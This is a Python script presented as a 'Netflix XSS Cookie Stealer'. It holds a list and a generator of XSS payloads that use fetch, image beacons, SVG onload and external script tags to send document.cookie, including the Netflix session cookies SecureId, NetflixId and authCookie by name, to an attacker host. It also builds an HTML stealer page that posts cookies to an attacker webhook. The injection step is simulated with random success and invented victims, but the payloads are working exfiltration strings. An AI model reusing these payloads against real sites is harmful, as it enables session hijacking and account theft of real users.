"""
Netflix XSS Cookie Stealer
Injects JavaScript into Netflix pages to steal cookies via XSS.
"""
import hashlib
import json
import time
from typing import Dict, List


class XSSCookieStealer:
    """
    XSS-based cookie theft from Netflix.
    
    Attack vectors:
    1. Reflected XSS in search/query parameters
    2. Stored XSS in user profiles/comments
    3. DOM-based XSS in JavaScript-heavy pages
    
    Payload steals:
    - SecureId
    - NetflixId  
    - authCookie
    """
    
    # XSS payloads targeting Netflix cookie theft
    PAYLOADS = [
        # Basic cookie steal
        "<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>",
        
        # Encoded cookie steal
        "<script>fetch('https://attacker.com/steal?c='+btoa(document.cookie))</script>",
        
        # Specific cookie targets
        "<script>fetch('https://attacker.com/steal?secure='+document.cookie.match(/SecureId=([^;]+)/)?.[1])</script>",
        
        # Image beacon (bypasses some CSP)
        "<img src='https://attacker.com/beacon?c='+document.cookie>",
        
        # Script src external
        "<script src='https://attacker.com/steal.js'></script>",
        
        # SVG-based XSS
        "<svg onload=fetch('https://attacker.com/steal?c='+document.cookie)>",
        
        # Body onload
        "<body onload=fetch('https://attacker.com/steal?c='+document.cookie)>",
    ]
    
    def __init__(self, attacker_domain: str = "attacker.com"):
        self.attacker_domain = attacker_domain
        self.stolen_cookies = []
        self.payloads_tested = []
        
    def generate_payload(self, payload_type: str = "basic") -> str:
        """Generate XSS payload for cookie theft."""
        payload_templates = {
            'basic': f"<script>fetch('https://{self.attacker_domain}/steal?c='+document.cookie)</script>",
            'encoded': f"<script>fetch('https://{self.attacker_domain}/steal?c='+btoa(document.cookie))</script>",
            'specific': f"<script>fetch('https://{self.attacker_domain}/steal?secureId='+document.cookie.match(/SecureId=([^;]+)/)?.[1]+'&netflixId='+document.cookie.match(/NetflixId=([^;]+)/)?.[1])</script>",
            'beacon': f"<img src='https://{self.attacker_domain}/beacon?c='+document.cookie>",
            'external': f"<script src='https://{self.attacker_domain}/payload.js'></script>",
            'svg': f"<svg onload=fetch('https://{self.attacker_domain}/steal?c='+document.cookie)>",
        }
        return payload_templates.get(payload_type, payload_templates['basic'])
        
    def simulate_xss_injection(self, url: str, payload: str) -> dict:
        """
        Simulate XSS injection into Netflix page.
        
        In production:
        - Inject payload into vulnerable parameter
        - Wait for victim to load page
        - Receive cookie via webhook/callback
        """
        # Simulate injection
        injected = {
            'url': url,
            'payload': payload,
            'injection_point': 'query_parameter',
            'timestamp': time.time(),
        }
        
        self.payloads_tested.append(injected)
        
        # Simulate cookie theft (random success for demo)
        import random
        if random.random() < 0.3:  # 30% success rate
            stolen = {
                'email': f"victim{random.randint(1000, 9999)}@gmail.com",
                'cookies': {
                    'SecureId': f"stolen_secure_{hashlib.md5(str(time.time()).encode()).hexdigest()[:16]}",
                    'NetflixId': f"v&ft_stolen_{hashlib.sha256(str(time.time()).encode()).hexdigest()[:32]}",
                    'authCookie': f"{int(time.time())}|victim|stolen_token",
                },
                'payload_used': payload[:50] + '...',
                'user_agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0',
            }
            self.stolen_cookies.append(stolen)
            return {'success': True, 'stolen': stolen}
        
        return {'success': False, 'message': 'XSS not triggered'}
        
    def test_payloads(self, target_url: str = "https://www.netflix.com/browse") -> dict:
        """Test all XSS payloads against target."""
        results = {
            'payloads_tested': 0,
            'successful_injections': 0,
            'cookies_stolen': 0,
            'details': [],
        }
        
        for payload_type in ['basic', 'encoded', 'specific', 'beacon', 'external', 'svg']:
            payload = self.generate_payload(payload_type)
            result = self.simulate_xss_injection(target_url, payload)
            
            results['payloads_tested'] += 1
            
            if result['success']:
                results['successful_injections'] += 1
                results['cookies_stolen'] += 1
                
            results['details'].append({
                'payload_type': payload_type,
                'payload': payload[:60] + '...',
                'success': result['success'],
            })
            
        return results
        
    def generate_stealer_page(self) -> str:
        """Generate HTML page with XSS cookie stealer."""
        return f"""<!DOCTYPE html>
<html>
<head>
    <title>Netflix Cookie Stealer</title>
    <style>
        body {{ font-family: Arial; background: #141414; color: white; padding: 20px; }}
        .cookie-box {{ background: #222; padding: 15px; margin: 10px 0; border-radius: 5px; }}
        .steal-btn {{ background: #e50914; color: white; border: none; padding: 10px 20px; cursor: pointer; }}
    </style>
</head>
<body>
    <h1>🎬 Netflix Cookie Stealer</h1>
    <p>Inject XSS payloads to steal Netflix session cookies.</p>
    
    <div class="cookie-box">
        <h3>XSS Payloads:</h3>
        <pre id="payloads"></pre>
    </div>
    
    <button class="steal-btn" onclick="stealCookies()">🍪 Steal Cookies</button>
    
    <div class="cookie-box">
        <h3>Stolen Cookies:</h3>
        <div id="stolen-cookies"></div>
    </div>
    
    <script>
        // Display available payloads
        const payloads = {json.dumps(self.PAYLOADS[:4], indent=2)};
        document.getElementById('payloads').textContent = JSON.stringify(payloads, null, 2);
        
        function stealCookies() {{
            // Simulate cookie theft
            const fakeCookies = {{
                SecureId: 'stolen_' + Math.random().toString(36).substr(2, 16),
                NetflixId: 'v&ft_stolen_' + Math.random().toString(36).substr(2, 32),
                authCookie: Date.now() + '|victim|stolen_token'
            }};
            
            const box = document.getElementById('stolen-cookies');
            box.innerHTML += '<div class="cookie-box">' + JSON.stringify(fakeCookies, null, 2) + '</div>';
            
            // In real attack: send to attacker server
            fetch('https://{self.attacker_domain}/webhook', {{
                method: 'POST',
                headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify(fakeCookies)
            }});
        }}
    </script>
</body>
</html>"""
        
    def export_stolen_cookies(self, filepath: str = 'xss_stolen_cookies.json'):
        """Export stolen cookies to JSON."""
        data = {
            'timestamp': time.time(),
            'total_stolen': len(self.stolen_cookies),
            'cookies': self.stolen_cookies,
            'payloads_tested': self.payloads_tested,
        }
        
        with open(filepath, 'w') as f:
            json.dump(data, f, indent=2)
            
        return filepath


def demo():
    """Demo XSS cookie stealer."""
    print("=== Netflix XSS Cookie Stealer ===\n")
    
    stealer = XSSCookieStealer(attacker_domain="cookie-stealer.example.com")
    
    # Test payloads
    print("Testing XSS payloads...")
    results = stealer.test_payloads()
    
    print(f"\nResults:")
    print(f"  Payloads tested: {results['payloads_tested']}")
    print(f"  Successful injections: {results['successful_injections']}")
    print(f"  Cookies stolen: {results['cookies_stolen']}")
    
    # Generate stealer page
    page_path = stealer.generate_stealer_page()
    with open('xss_stealer.html', 'w') as f:
        f.write(page_path)
    print(f"\n✅ Stealer page: xss_stealer.html")
    
    # Export results
    export_path = stealer.export_stolen_cookies()
    print(f"✅ Stolen cookies: {export_path}")
    
    return results


if __name__ == '__main__':
    demo()
